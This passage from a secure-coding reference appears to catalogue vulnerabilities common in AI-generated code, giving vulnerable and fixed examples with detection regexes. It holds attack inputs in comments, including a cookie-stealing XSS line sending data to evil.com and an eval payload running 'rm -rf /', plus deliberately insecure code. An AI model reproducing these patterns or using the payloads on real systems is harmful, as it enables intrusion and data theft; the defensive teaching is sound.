exec\.Command\s*\(\s*"sh"\s*,\s*"-c"\s*,.*\+
```

**False positive considerations:**
- `shell=True` with a completely static command string (no user input)
- `exec` used for build scripts or CLI tools where input is trusted

#### Auto-Fix Feasibility

**Partially automatable.** Convert `shell=True` calls to argument lists. Replace `os.system` with `subprocess.run`. Suggest `execFile` over `exec`. Input validation patterns need human review for the appropriate allowlist.

#### Related Patterns

- **VC-030** (Path traversal): Often co-occurs — file paths used in shell commands
- **VC-006** (Code injection): Similar root cause — executing user-controlled strings

---

### VC-006: Code Injection via eval/exec

**CWE Mapping:** CWE-94 (Improper Control of Generation of Code), CWE-95 (Eval Injection)
**Severity:** CRITICAL
**CVSS v3.1 Estimate:** 9.1-9.8
**Prevalence in AI code:** 9.87% of all weaknesses found (Fu et al. — second most common after CWE-330)
**Languages affected:** Python, JavaScript, PHP, Ruby
**AI tools known to produce this:** GitHub Copilot, ChatGPT, CodeLlama, DeepSeek

#### Why AI Produces This

`eval()` is the simplest way to handle dynamic expressions — calculators, configuration parsing, template rendering. AI models reach for it because it requires the least code. Training data is full of calculator examples, JSON parsing shortcuts, and dynamic property access using `eval()`.

#### Vulnerable Code Examples

**Python:**
```python
# Pattern 1: Calculator
def calculate(expression):
    return eval(expression)  # User sends: __import__('os').system('rm -rf /')

# Pattern 2: Dynamic config
def apply_config(config_str):
    config = eval(config_str)  # Arbitrary code execution
    return config

# Pattern 3: exec for dynamic class creation
def create_handler(code):
    exec(code)  # Full arbitrary code execution
    return locals()['handler']
```

**JavaScript:**
```javascript
// Pattern 1: eval for JSON parsing (outdated pattern)
function parseData(data) {
  return eval('(' + data + ')');
}

// Pattern 2: Function constructor
const fn = new Function('x', userExpression);
const result = fn(input);

// Pattern 3: setTimeout with string
setTimeout("processData('" + userInput + "')", 1000);
```

**PHP:**
```php
// Common in AI-generated PHP
$result = eval("return " . $_GET['expr'] . ";");
```

#### Correct/Fixed Code Examples

**Python:**
```python
import ast
import operator

# Safe calculator using ast.literal_eval or custom parser
OPERATORS = {
    ast.Add: operator.add,
    ast.Sub: operator.sub,
    ast.Mult: operator.mul,
    ast.Div: operator.truediv,
}

def safe_calculate(expression):
    tree = ast.parse(expression, mode='eval')
    return _eval_node(tree.body)

def _eval_node(node):
    if isinstance(node, ast.Constant):
        if isinstance(node.value, (int, float)):
            return node.value
        raise ValueError("Invalid value")
    elif isinstance(node, ast.BinOp):
        left = _eval_node(node.left)
        right = _eval_node(node.right)
        op = OPERATORS.get(type(node.op))
        if op is None:
            raise ValueError("Unsupported operator")
        return op(left, right)
    raise ValueError("Invalid expression")
```

**JavaScript:**
```javascript
// Use JSON.parse for data
function parseData(data) {
  return JSON.parse(data);
}

// Use a safe expression evaluator library (e.g., mathjs)
const math = require('mathjs');
const result = math.evaluate(expression); // sandboxed

// setTimeout with function reference
setTimeout(() => processData(userInput), 1000);
```

#### Detection Strategy

**AST patterns:**
- Python: `Call` node with `func.id` in `['eval', 'exec', 'compile']` where argument is not a `Constant`
- JavaScript: `CallExpression` with `callee.name === 'eval'` or `callee.object.name === 'Function'`; `NewExpression` with `Function`; `setTimeout/setInterval` with string first arg

**Regex patterns:**
```
eval\s*\([^)]*(?:request|req\.|input|params|query|body|data|user)
exec\s*\([^)]*(?:request|req\.|input|params)
new\s+Function\s*\(.*(?:req|input|user|data)
setTimeout\s*\(\s*["'`]
```

#### Auto-Fix Feasibility

**Partially automatable.** For JSON parsing: replace `eval` with `JSON.parse`. For calculators: suggest safe expression evaluator library. For `setTimeout` strings: convert to arrow functions. Dynamic code execution has no safe auto-fix — requires redesign.

---

### VC-007: LDAP Injection

**CWE Mapping:** CWE-90 (Improper Neutralization of Special Elements used in an LDAP Query)
**Severity:** HIGH
**CVSS v3.1 Estimate:** 7.5-8.6
**Prevalence in AI code:** Lower frequency but high impact; appears in enterprise integration code
**Languages affected:** Python, Java, JavaScript, C#
**AI tools known to produce this:** ChatGPT, Copilot when generating Active Directory / LDAP integration

#### Why AI Produces This

LDAP integration code is relatively niche. Training data contains many examples that concatenate user input directly into LDAP filter strings. The special characters `*`, `(`, `)`, `\`, and NUL are LDAP metacharacters but not obviously dangerous like SQL quotes.

#### Vulnerable Code Examples

**Python (python-ldap):**
```python
import ldap

def authenticate(username, password):
    conn = ldap.initialize('ldap://directory.example.com')
    # CWE-90: user input directly in filter
    filter_str = f"(&(uid={username})(userPassword={password}))"
    result = conn.search_s('dc=example,dc=com', ldap.SCOPE_SUBTREE, filter_str)
    return len(result) > 0
# Attack: username = "*)(uid=*))(|(uid=*" → returns all users
```

**Java:**
```java
public boolean authenticate(String username, String password) {
    String filter = "(&(uid=" + username + ")(userPassword=" + password + "))";
    SearchControls sc = new SearchControls();
    sc.setSearchScope(SearchControls.SUBTREE_SCOPE);
    NamingEnumeration<?> results = ctx.search("dc=example,dc=com", filter, sc);
    return results.hasMore();
}
```

#### Correct/Fixed Code Examples

**Python:**
```python
import ldap
from ldap.filter import escape_filter_chars

def authenticate(username, password):
    conn = ldap.initialize('ldap://directory.example.com')
    safe_username = escape_filter_chars(username)
    filter_str = f"(uid={safe_username})"
    result = conn.search_s('dc=example,dc=com', ldap.SCOPE_SUBTREE, filter_str)
    if not result:
        return False
    # Bind as the found user to verify password
    user_dn = result[0][0]
    try:
        conn.simple_bind_s(user_dn, password)
        return True
    except ldap.INVALID_CREDENTIALS:
        return False
```

#### Detection Strategy

**Regex patterns:**
```
ldap.*search.*f["'].*\{
ldap.*search.*["'].*\+
\.search\s*\(.*["'].*\(\&\(.*\+
```

**AST pattern:** Calls to LDAP search methods where the filter argument contains string interpolation.

#### Auto-Fix Feasibility

**Yes.** Apply `ldap.filter.escape_filter_chars()` (Python) or equivalent escaping function to all user inputs before inclusion in LDAP filters.

---

### VC-008: XML External Entity (XXE) Injection

**CWE Mapping:** CWE-611 (Improper Restriction of XML External Entity Reference)
**Severity:** HIGH
**CVSS v3.1 Estimate:** 7.5-9.1
**Prevalence in AI code:** Documented in OWASP Top 10 (A05:2021); AI tools consistently generate XML parsers with default (unsafe) settings
**Languages affected:** Python, Java, JavaScript, PHP, C#, Go
**AI tools known to produce this:** All major AI tools when generating XML parsing code

#### Why AI Produces This

Most XML parser libraries have unsafe defaults — external entity processing is enabled by default. AI models generate the simplest parser initialization, which uses default settings. The model doesn't add the extra lines needed to disable external entities because training examples rarely include them.

#### Vulnerable Code Examples

**Python (multiple parsers):**
```python
# Pattern 1: etree (lxml) — unsafe by default
from lxml import etree
def parse_xml(xml_string):
    doc = etree.fromstring(xml_string)  # XXE enabled
    return doc

# Pattern 2: xml.etree.ElementTree — partially safe but...
import xml.etree.ElementTree as ET
tree = ET.parse(xml_file)  # Vulnerable to billion laughs (DoS)

# Pattern 3: xml.dom.minidom
from xml.dom.minidom import parseString
doc = parseString(xml_string)  # XXE enabled
```

**Java (most dangerous — XXE is default):**
```java
// Pattern 1: DocumentBuilderFactory
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
Document doc = db.parse(new InputSource(new StringReader(xmlString)));
// XXE fully enabled by default!

// Pattern 2: SAXParser
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser sp = spf.newSAXParser();
sp.parse(new InputSource(new StringReader(xmlString)), handler);
```

**JavaScript (Node.js):**
```javascript
// libxmljs — unsafe by default
const libxmljs = require('libxmljs');
const doc = libxmljs.parseXmlString(xmlString); // XXE enabled
```

#### Correct/Fixed Code Examples

**Python:**
```python
from lxml import etree

def parse_xml_safe(xml_string):
    parser = etree.XMLParser(
        resolve_entities=False,
        no_network=True,
        dtd_validation=False,
        load_dtd=False
    )
    doc = etree.fromstring(xml_string.encode(), parser)
    return doc

# Or use defusedxml (recommended)
import defusedxml.ElementTree as ET
tree = ET.parse(xml_file)  # Safe by default
```

**Java:**
```java
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
// Disable all external entities
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
dbf.setAttribute(XMLConstants.ACCESS_EXTERNAL_DTD, "");
dbf.setAttribute(XMLConstants.ACCESS_EXTERNAL_SCHEMA, "");
DocumentBuilder db = dbf.newDocumentBuilder();
```

#### Detection Strategy

**AST patterns:**
- Python: `etree.fromstring()`, `etree.parse()`, `ET.parse()` without `defusedxml` import; `lxml.etree.XMLParser()` without `resolve_entities=False`
- Java: `DocumentBuilderFactory.newInstance()` without subsequent `setFeature` calls disabling entities

**Regex patterns:**
```
etree\.fromstring\s*\(
etree\.parse\s*\(
DocumentBuilderFactory\.newInstance\(\)
SAXParserFactory\.newInstance\(\)
parseXmlString\s*\(
```

Then check for ABSENCE of:
```
resolve_entities\s*=\s*False
defusedxml
disallow-doctype-decl.*true
external-general-entities.*false
```

#### Auto-Fix Feasibility

**Yes — highly automatable.** Add the defensive configuration lines. For Python, suggest replacing `import xml.etree.ElementTree` with `import defusedxml.ElementTree`. For Java, add the `setFeature` calls.

---

### VC-009: Server-Side Template Injection (SSTI)

**CWE Mapping:** CWE-1336 (Improper Neutralization of Special Elements Used in a Template Engine)
**Severity:** CRITICAL
**CVSS v3.1 Estimate:** 8.6-9.8
**Prevalence in AI code:** Less frequent but extremely dangerous when it appears
**Languages affected:** Python (Jinja2, Mako), JavaScript (EJS, Pug, Nunjucks), Java (Thymeleaf, Freemarker), Ruby (ERB)
**AI tools known to produce this:** ChatGPT, Copilot in template-rendering contexts

#### Why AI Produces This

The model generates the simplest rendering pattern: `render_template_string(user_input)` instead of `render_template('template.html', data=user_input)`. It treats template rendering as "just string processing" and doesn't distinguish between rendering a template file (safe) and rendering user input AS a template (unsafe).

#### Vulnerable Code Examples

**Python (Flask/Jinja2):**
```python
from flask import Flask, request, render_template_string

@app.route('/greet')
def greet():
    name = request.args.get('name', 'World')
    # CWE-1336: User input rendered AS a template
    return render_template_string(f'<h1>Hello {name}!</h1>')
    # Attack: name = {{config.items()}} or {{''.__class__.__mro__[1].__subclasses__()}}

# The "almost right" version — looks like it uses a template but doesn't
@app.route('/profile')
def profile():
    template = request.args.get('template', '<h1>{{name}}</h1>')
    return render_template_string(template, name=current_user.name)
    # The template ITSELF is user-controlled
```

**JavaScript (EJS):**
```javascript
app.get('/preview', (req, res) => {
  const template = req.body.template;
  const html = ejs.render(template, { user: req.user }); // SSTI
  res.send(html);
});
```

#### Correct/Fixed Code Examples

**Python:**
```python
from flask import render_template
from markupsafe import escape

@app.route('/greet')
def greet():
    name = request.args.get('name', 'World')
    # Safe: render a template FILE with data as context
    return render_template('greet.html', name=name)

# If dynamic templates are truly needed, use sandboxed environment
from jinja2.sandbox import SandboxedEnvironment
env = SandboxedEnvironment()
template = env.from_string(user_template)
result = template.render(name=name)
```

#### Detection Strategy

**AST patterns:**
- Python: `render_template_string()` calls where argument contains user input or f-string
- JavaScript: `ejs.render()` / `nunjucks.renderString()` where first arg is from request

**Regex patterns:**
```
render_template_string\s*\(
ejs\.render\s*\(\s*req\.
nunjucks\.renderString\s*\(.*req\.
Template\s*\(\s*req\.
```

#### Auto-Fix Feasibility

**Partially automatable.** Replace `render_template_string` with `render_template` + file. For dynamic templates, suggest `SandboxedEnvironment`. Requires understanding if the template is truly dynamic by design.

---

### VC-010: HTTP Header / CRLF Injection

**CWE Mapping:** CWE-113 (Improper Neutralization of CRLF Sequences in HTTP Headers)
**Severity:** MEDIUM
**CVSS v3.1 Estimate:** 5.4-7.5
**Prevalence in AI code:** Lower frequency; appears in redirect and response header construction
**Languages affected:** Python, JavaScript, Java, PHP
**AI tools known to produce this:** ChatGPT, Copilot in redirect/header manipulation code

#### Why AI Produces This

AI generates header values using string interpolation from user input. The model doesn't consider that `\r\n` characters in a header value can inject additional headers or split the HTTP response.

#### Vulnerable Code Examples

**Python (Flask):**
```python
@app.route('/redirect')
def redirect_handler():
    url = request.args.get('url', '/')
    response = make_response('', 302)
    response.headers['Location'] = url  # CRLF injection possible
    return response
    # Attack: url = "http://evil.com\r\nSet-Cookie: session=malicious"
```

**JavaScript (Express):**
```javascript
app.get('/redirect', (req, res) => {
  res.setHeader('Location', req.query.url); // CRLF injection
  res.status(302).send();
});
```

#### Correct/Fixed Code Examples

```python
import re

@app.route('/redirect')
def redirect_handler():
    url = request.args.get('url', '/')
    # Strip CRLF characters
    safe_url = re.sub(r'[\r\n]', '', url)
    # Better: validate against allowlist of domains
    if not is_safe_redirect_url(safe_url):
        safe_url = '/'
    return redirect(safe_url)
```

#### Detection Strategy

**Regex:**
```
\.headers\[.*\]\s*=\s*(?:request|req)\.(args|query|params)
setHeader\s*\(.*,\s*req\.(query|body|params)
response\.header\s*\(.*,\s*req\.
```

#### Auto-Fix Feasibility

**Yes.** Strip `\r` and `\n` from header values. For redirects, use framework's built-in `redirect()` which typically handles this.

---

### VC-011: Log Injection

**CWE Mapping:** CWE-117 (Improper Output Neutralization for Logs)
**Severity:** MEDIUM
**CVSS v3.1 Estimate:** 5.3-6.5
**Prevalence in AI code:** **88% failure rate** (Veracode 2025) — the worst-performing category
**Languages affected:** All languages
**AI tools known to produce this:** All major AI tools — this is the most universally produced vulnerability

#### Why AI Produces This

Logging user input is a fundamental pattern taught in every tutorial. AI models log request data, usernames, search terms, and error details directly without sanitization. The model treats logging as a "safe" operation and never considers that log entries could be manipulated to forge log entries, inject false audit trails, or exploit log viewers.

#### Vulnerable Code Examples

**Python:**
```python
import logging
logger = logging.getLogger(__name__)

@app.route('/login', methods=['POST'])
def login():
    username = request.form['username']
    logger.info(f"Login attempt for user: {username}")
    # Attack: username = "admin\n2026-03-14 INFO Login successful for user: admin"
    # This creates a fake "successful login" log entry

    if not authenticate(username, password):
        logger.warning(f"Failed login for {username} from {request.remote_addr}")
        return jsonify(error="Invalid credentials"), 401
```

**JavaScript:**
```javascript
app.post('/api/search', (req, res) => {
  console.log(`Search query: ${req.body.query}`);
  // Attack: query = "test\n[ERROR] Database connection failed - shutting down"
  // Creates panic in ops team monitoring logs
});
```

**Java:**
```java
logger.info("User {} attempted access to {}", username, resource);
// SLF4J/Logback: parameterized logging prevents format string injection
// BUT does not prevent CRLF injection in the values themselves
```

#### Correct/Fixed Code Examples

**Python:**
```python
import re

def sanitize_log_input(value):
    """Remove newlines and control characters from log input."""
    if not isinstance(value, str):
        value = str(value)
    return re.sub(r'[\r\n\t]', ' ', value)[:500]  # Also truncate

@app.route('/login', methods=['POST'])
def login():
    username = sanitize_log_input(request.form.get('username', ''))
    logger.info("Login attempt for user: %s", username)
    # Use %s formatting (not f-string) for structured logging
```

**JavaScript:**
```javascript
function sanitizeForLog(value) {
  return String(value).replace(/[\r\n\t]/g, ' ').slice(0, 500);
}

app.post('/api/search', (req, res) => {
  logger.info('Search query', { query: sanitizeForLog(req.body.query) });
  // Use structured logging (JSON) instead of string interpolation
});
```

#### Detection Strategy

**AST patterns:**
- `logger.info/warning/error/debug()` or `console.log()` calls where arguments include `request.*` / `req.*` data without passing through a sanitization function
- f-strings or template literals inside logging calls containing request data

**Regex patterns:**
```
logger\.\w+\s*\(\s*f["'].*(?:request|req\.)
console\.log\s*\(\s*`.*\$\{req\.
logging\.\w+\s*\(\s*f["'].*(?:request|req\.)
```

**False positive considerations:**
- Structured logging with JSON output (less vulnerable to CRLF)
- Logging of non-user-controlled values (internal metrics, timestamps)

#### Auto-Fix Feasibility

**Yes — highly automatable.** Wrap user input in a `sanitize_log_input()` function that strips newlines and control characters. Suggest structured (JSON) logging instead of string-based logging.

---

## Category 2: Cross-Site Scripting (XSS)

### VC-012: XSS via dangerouslySetInnerHTML

**CWE Mapping:** CWE-79 (Improper Neutralization of Input During Web Page Generation)
**Severity:** HIGH
**CVSS v3.1 Estimate:** 6.1-8.0
**Prevalence in AI code:** XSS has 86% failure rate overall (Veracode); 9.55% of all weaknesses (Fu et al.); dangerouslySetInnerHTML is the primary React pattern
**Languages affected:** JavaScript/TypeScript (React)
**AI tools known to produce this:** All major AI tools when generating React code

#### Why AI Produces This

When AI models need to render HTML content (rich text, markdown, CMS content), `dangerouslySetInnerHTML` is the standard React escape hatch. The model reaches for it because React's default JSX escaping prevents HTML rendering. The model correctly solves the "render HTML" problem but doesn't add sanitization.

#### Vulnerable Code Examples

**React:**
```jsx
// Pattern 1: Direct user input
function Comment({ comment }) {
  return (
    <div dangerouslySetInnerHTML={{ __html: comment.body }} />
  );
}

// Pattern 2: Markdown rendering without sanitization
function BlogPost({ content }) {
  const html = marked.parse(content); // Markdown to HTML
  return <div dangerouslySetInnerHTML={{ __html: html }} />;
  // marked.parse does NOT sanitize — script tags pass through
}

// Pattern 3: CMS/API content
function Page({ pageData }) {
  return (
    <article dangerouslySetInnerHTML={{ __html: pageData.content }} />
  );
}

// The "almost right" version — sanitizes but with the wrong library
function RichText({ html }) {
  const clean = html.replace(/<script>/gi, ''); // Trivially bypassed
  return <div dangerouslySetInnerHTML={{ __html: clean }} />;
  // Bypass: <img src=x onerror="alert(1)"> or <SCRIPT> or <script >
}
```

#### Correct/Fixed Code Examples

```jsx
import DOMPurify from 'dompurify';

// Pattern 1: Sanitize with DOMPurify
function Comment({ comment }) {
  const sanitized = DOMPurify.sanitize(comment.body);
  return <div dangerouslySetInnerHTML={{ __html: sanitized }} />;
}

// Pattern 2: Markdown with sanitization
import { marked } from 'marked';
import DOMPurify from 'dompurify';

function BlogPost({ content }) {
  const rawHtml = marked.parse(content);
  const safeHtml = DOMPurify.sanitize(rawHtml);
  return <div dangerouslySetInnerHTML={{ __html: safeHtml }} />;
}

// Pattern 3: If possible, avoid dangerouslySetInnerHTML entirely
// Use a React markdown renderer that doesn't use innerHTML
import ReactMarkdown from 'react-markdown';

function BlogPost({ content }) {
  return <ReactMarkdown>{content}</ReactMarkdown>;
}
```

#### Detection Strategy

**AST patterns:**
- JSX attribute `dangerouslySetInnerHTML` where the `__html` value is:
  - A variable that traces back to props, state from API, or user input
  - NOT wrapped in `DOMPurify.sanitize()` or equivalent

**Regex patterns:**
```
dangerouslySetInnerHTML\s*=\s*\{\s*\{\s*__html\s*:
```

Then check for ABSENCE of:
```
DOMPurify\.sanitize
sanitize-html
xss\(
```

**False positive considerations:**
- `dangerouslySetInnerHTML` with `DOMPurify.sanitize()` wrapping the value
- Static HTML strings (not from user input)
- Server-rendered HTML from a trusted CMS with server-side sanitization

#### Auto-Fix Feasibility

**Yes.** Wrap the `__html` value with `DOMPurify.sanitize()`. Add `import DOMPurify from 'dompurify'` if not present. For markdown, suggest `ReactMarkdown` as an alternative.

---

### VC-013: XSS via Vue v-html

**CWE Mapping:** CWE-79
**Severity:** HIGH
**CVSS v3.1 Estimate:** 6.1-8.0
**Prevalence in AI code:** Common in AI-generated Vue.js code
**Languages affected:** JavaScript/TypeScript (Vue.js)
**AI tools known to produce this:** ChatGPT, Copilot, Claude, Cursor

#### Vulnerable Code Examples

```vue
<template>
  <!-- Pattern 1: Direct user data binding -->
  <div v-html="userComment"></div>

  <!-- Pattern 2: Computed HTML from API -->
  <div v-html="articleContent"></div>

  <!-- Pattern 3: Constructed HTML -->
  <div v-html="'<p>' + message + '</p>'"></div>
</template>

<script>
export default {
  data() {
    return {
      userComment: '', // From API/user input
      articleContent: '', // From CMS
      message: '' // From form input
    };
  }
};
</script>
```

#### Correct/Fixed Code

```vue
<template>
  <!-- Use text interpolation (auto-escaped) when possible -->
  <div>{{ userComment }}</div>

  <!-- When HTML is needed, sanitize -->
  <div v-html="sanitizedContent"></div>
</template>

<script>
import DOMPurify from 'dompurify';

export default {
  computed: {
    sanitizedContent() {
      return DOMPurify.sanitize(this.articleContent);
    }
  }
};
</script>
```

#### Detection Strategy

**Regex:** `v-html\s*=`
Then check if the bound value passes through `DOMPurify.sanitize` or equivalent.

#### Auto-Fix Feasibility

**Yes.** Same as VC-012 — wrap with DOMPurify.

---

### VC-014: XSS via Angular bypassSecurityTrust

**CWE Mapping:** CWE-79
**Severity:** HIGH
**CVSS v3.1 Estimate:** 6.1-8.0
**Languages affected:** TypeScript (Angular)

#### Vulnerable Code Examples

```typescript
import { DomSanitizer } from '@angular/platform-browser';

@Component({...})
export class ContentComponent {
  constructor(private sanitizer: DomSanitizer) {}

  getContent(html: string) {
    // Bypasses Angular's built-in XSS protection
    return this.sanitizer.bypassSecurityTrustHtml(html);
  }

  getUrl(url: string) {
    return this.sanitizer.bypassSecurityTrustResourceUrl(url);
  }
}
```

#### Detection Strategy

**Regex:**
```
bypassSecurityTrust(?:Html|Style|Script|Url|ResourceUrl)\s*\(
```

#### Auto-Fix Feasibility

**Partially.** Replace `bypassSecurityTrustHtml` with `sanitize(SecurityContext.HTML, value)` for most cases. Requires understanding if bypass is intentional.

---

### VC-015: XSS via innerHTML Assignment

**CWE Mapping:** CWE-79
**Severity:** HIGH
**CVSS v3.1 Estimate:** 6.1-7.5
**Languages affected:** JavaScript/TypeScript (vanilla JS, jQuery)

#### Vulnerable Code Examples

```javascript
// Pattern 1: Direct innerHTML
function displayResults(results) {
  document.getElementById('output').innerHTML = results;
}

// Pattern 2: jQuery .html()
$('#output').html(userInput);

// Pattern 3: Building HTML from user data
function renderUsers(users) {
  let html = '';
  users.forEach(u => {
    html += `<div class="user"><h3>${u.name}</h3><p>${u.bio}</p></div>`;
  });
  document.getElementById('list').innerHTML = html;
}
```

#### Correct/Fixed Code Examples

```javascript
// Use textContent for text-only content
document.getElementById('output').textContent = results;

// Use DOM APIs for structured content
function renderUsers(users) {
  const list = document.getElementById('list');
  list.textContent = ''; // Clear safely
  users.forEach(u => {
    const div = document.createElement('div');
    div.className = 'user';
    const h3 = document.createElement('h3');
    h3.textContent = u.name; // Auto-escaped
    const p = document.createElement('p');
    p.textContent = u.bio; // Auto-escaped
    div.append(h3, p);
    list.appendChild(div);
  });
}

// Or sanitize if HTML is needed
import DOMPurify from 'dompurify';
document.getElementById('output').innerHTML = DOMPurify.sanitize(htmlContent);
```

#### Detection Strategy

**Regex:**
```
\.innerHTML\s*=
\.outerHTML\s*=
\$\(.*\)\.html\s*\(
```

**AST pattern:** Assignment where LHS is `MemberExpression` with property `innerHTML` and RHS traces to user input.

#### Auto-Fix Feasibility

**Partially.** Replace `.innerHTML =` with `.textContent =` for text-only cases. For HTML content, wrap with DOMPurify. Automated distinction between text-only and HTML-needed cases is imperfect.

---

### VC-016: XSS via document.write

**CWE Mapping:** CWE-79
**Severity:** HIGH
**CVSS v3.1 Estimate:** 6.1-7.5
**Languages affected:** JavaScript

#### Vulnerable Code Examples

```javascript
// AI sometimes generates document.write for simple pages
document.write('<h1>' + userInput + '</h1>');
document.write(`<div>${location.hash.slice(1)}</div>`);
```

#### Detection Strategy

**Regex:** `document\.write\s*\(` — this is almost always a vulnerability or anti-pattern.

#### Auto-Fix Feasibility

**Yes.** Replace with DOM manipulation (`createElement` + `textContent`).

---

### VC-017: XSS via Missing Output Encoding

**CWE Mapping:** CWE-79, CWE-116 (Improper Encoding or Escaping of Output)
**Severity:** HIGH
**CVSS v3.1 Estimate:** 6.1-7.5
**Prevalence in AI code:** Extremely common in server-rendered HTML
**Languages affected:** Python, JavaScript, Java, PHP, Go

#### Vulnerable Code Examples

**Python (Flask without Jinja2 auto-escaping):**
```python
@app.route('/search')
def search():
    query = request.args.get('q', '')
    return f'<h1>Results for: {query}</h1>'  # No escaping
    # Attack: q=<script>document.location='http://evil.com/steal?c='+document.cookie</script>
```

**Express.js (without template engine):**
```javascript
app.get('/search', (req, res) => {
  res.send(`<h1>Results for: ${req.query.q}</h1>`); // No escaping
});
```

**Go:**
```go
// Using text/template instead of html/template
import "text/template"

func searchHandler(w http.ResponseWriter, r *http.Request) {
    query := r.URL.Query().Get("q")
    tmpl := template.Must(template.New("").Parse(`<h1>Results for: {{.}}</h1>`))
    tmpl.Execute(w, query) // text/template does NOT auto-escape!
}
```

#### Correct/Fixed Code Examples

**Go (critical distinction):**
```go
// Use html/template — NOT text/template — for HTML output
import "html/template"

func searchHandler(w http.ResponseWriter, r *http.Request) {
    query := r.URL.Query().Get("q")
    tmpl := template.Must(template.New("").Parse(`<h1>Results for: {{.}}</h1>`))
    tmpl.Execute(w, query) // html/template auto-escapes!
}
```

#### Detection Strategy

**Go-specific (high-value detection):**
```
import\s+"text/template"  # Should be html/template for HTML output
```

**Python:**
```
return\s+f['"]<  # Returning f-string HTML without template engine
res\.send\s*\(\s*`<  # Sending template literal HTML
```

---

## Category 3: Authentication & Session Management

### VC-018: Hardcoded Credentials

**CWE Mapping:** CWE-798 (Use of Hard-coded Credentials), CWE-259 (Use of Hard-coded Password)
**Severity:** CRITICAL
**CVSS v3.1 Estimate:** 7.5-9.8
**Prevalence in AI code:** 2.55% of all weaknesses (Fu et al.); CWE-798 in MITRE Top 25; ubiquitous in AI code
**Languages affected:** All languages
**AI tools known to produce this:** All major AI tools — one of the most universal patterns

#### Why AI Produces This

AI models are trained on tutorials, examples, and demo code where hardcoded credentials are used as placeholders. The model reproduces these "example" values faithfully. Values like `'secret'`, `'password123'`, `'change-me'`, `'your-api-key-here'` are so common in training data that the model treats them as the standard way to initialize credentials. The model doesn't distinguish between "demo code" and "production code."

#### Vulnerable Code Examples

**Python:**
```python
# Pattern 1: Obvious placeholder that ships to production
app.config['SECRET_KEY'] = 'super-secret-key-123'
JWT_SECRET = 'my-jwt-secret'

# Pattern 2: Database credentials
DATABASE_URL = 'postgresql://admin:password123@localhost:5432/myapp'

# Pattern 3: API keys
STRIPE_API_KEY = 'sk_test_4eC39HqLyjWDarjtT1zdp7dc'
AWS_SECRET_KEY = 'wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY'

# Pattern 4: The subtle one — looks like env var but has fallback
SECRET_KEY = os.environ.get('SECRET_KEY', 'fallback-secret-not-so-secret')
# The fallback IS the production value if env var isn't set
```

**JavaScript:**
```javascript
// Pattern 1: Direct assignment
const JWT_SECRET = 'change-me-later'; // Never changed
const DB_PASSWORD = 'admin123';

// Pattern 2: Config object
const config = {
  database: {
    host: 'localhost',
    user: 'root',
    password: 'admin123',
    database: 'myapp'
  },
  jwt: {
    secret: 'my-secret-key',
    expiresIn: '24h'
  }
};

// Pattern 3: .env.example values used as defaults
const apiKey = process.env.API_KEY || 'sk-1234567890abcdef';
```

**Go:**
```go
var (
    jwtSecret = []byte("secret")
    dbPass    = "password123"
    apiKey    = "AKIAIOSFODNN7EXAMPLE"
)
```

**Java:**
```java
@Value("${jwt.secret:default-secret}")
private String jwtSecret; // Spring default = hardcoded secret

private static final String API_KEY = "AIzaSyDaGmWKa4JsXZ-HjGw7ISLn_3namBGewQe";
```

#### Correct/Fixed Code Examples

**Python:**
```python
import os

# Required env vars — fail loudly if missing
SECRET_KEY = os.environ['SECRET_KEY']  # KeyError if not set
JWT_SECRET = os.environ['JWT_SECRET']
DATABASE_URL = os.environ['DATABASE_URL']

# Or with validation at startup
def get_required_env(key):
    value = os.environ.get(key)
    if not value:
        raise RuntimeError(f"Required environment variable {key} is not set")
    return value

SECRET_KEY = get_required_env('SECRET_KEY')
```

**JavaScript:**
```javascript
function requireEnv(key) {
  const value = process.env[key];
  if (!value) {
    throw new Error(`Required environment variable ${key} is not set`);
  }
  return value;
}

const config = {
  jwt: { secret: requireEnv('JWT_SECRET') },
  database: { url: requireEnv('DATABASE_URL') },
  stripe: { key: requireEnv('STRIPE_API_KEY') }
};
```

#### Detection Strategy

**Regex patterns (detecting common credential patterns):**
```
(?i)(password|passwd|pwd)\s*[:=]\s*['"][^'"]{4,}['"]
(?i)(secret|secret_key|jwt_secret)\s*[:=]\s*['"][^'"]{4,}['"]
(?i)(api[_-]?key|apikey)\s*[:=]\s*['"][^'"]{8,}['"]
(?i)(token|auth_token|access_token)\s*[:=]\s*['"][^'"]{8,}['"]
(?i)(aws_secret|aws_access)\s*[:=]\s*['"][A-Za-z0-9/+=]{20,}['"]
# Detect common test/example values
sk_test_[A-Za-z0-9]{24}
sk_live_[A-Za-z0-9]{24}
AKIA[A-Z0-9]{16}
AIzaSy[A-Za-z0-9_-]{33}
ghp_[A-Za-z0-9]{36}
```

**The hardest pattern to detect (env var with hardcoded fallback):**
```
os\.environ\.get\s*\(\s*['"][^'"]+['"]\s*,\s*['"][^'"]{8,}['"]\s*\)
process\.env\.\w+\s*\|\|\s*['"][^'"]{8,}['"]
```

**False positive considerations:**
- Test files using test credentials
- Example/documentation files
- Constants that are not actually secrets (application names, versions)
- Encryption keys for test fixtures

#### Auto-Fix Feasibility

**Partially automatable.** Replace hardcoded value with `os.environ['KEY']` / `process.env.KEY`. Cannot auto-generate the actual secret or configure the deployment environment. Can flag but human must provision the real secret.

---

### VC-019: Weak Password Hashing

**CWE Mapping:** CWE-327 (Broken/Risky Crypto Algorithm), CWE-328 (Weak Hash), CWE-916 (Insufficient Computational Effort)
**Severity:** HIGH
**CVSS v3.1 Estimate:** 7.4-8.1
**Prevalence in AI code:** Common; CWE-327 found in 3 of 628 weaknesses (Fu et al.) but likely undercounted by static analysis
**Languages affected:** All languages
**AI tools known to produce this:** All — DeepSeek-R1 specifically documented as defaulting to MD5/SHA-1

#### Why AI Produces This

Training data contains millions of examples of `hashlib.md5()` and `hashlib.sha256()` for "hashing" — most not in a password context. The model doesn't distinguish between hashing for integrity checks (where SHA-256 is fine) and hashing for password storage (where it's insufficient). Modern GPUs can test **180 billion MD5** and **65 billion SHA-256** attempts per second.

#### Vulnerable Code Examples

**Python:**
```python
import hashlib

# Pattern 1: MD5 (worst)
def hash_password(password):
    return hashlib.md5(password.encode()).hexdigest()

# Pattern 2: SHA-256 without salt (common AI pattern)
def hash_password(password):
    return hashlib.sha256(password.encode()).hexdigest()

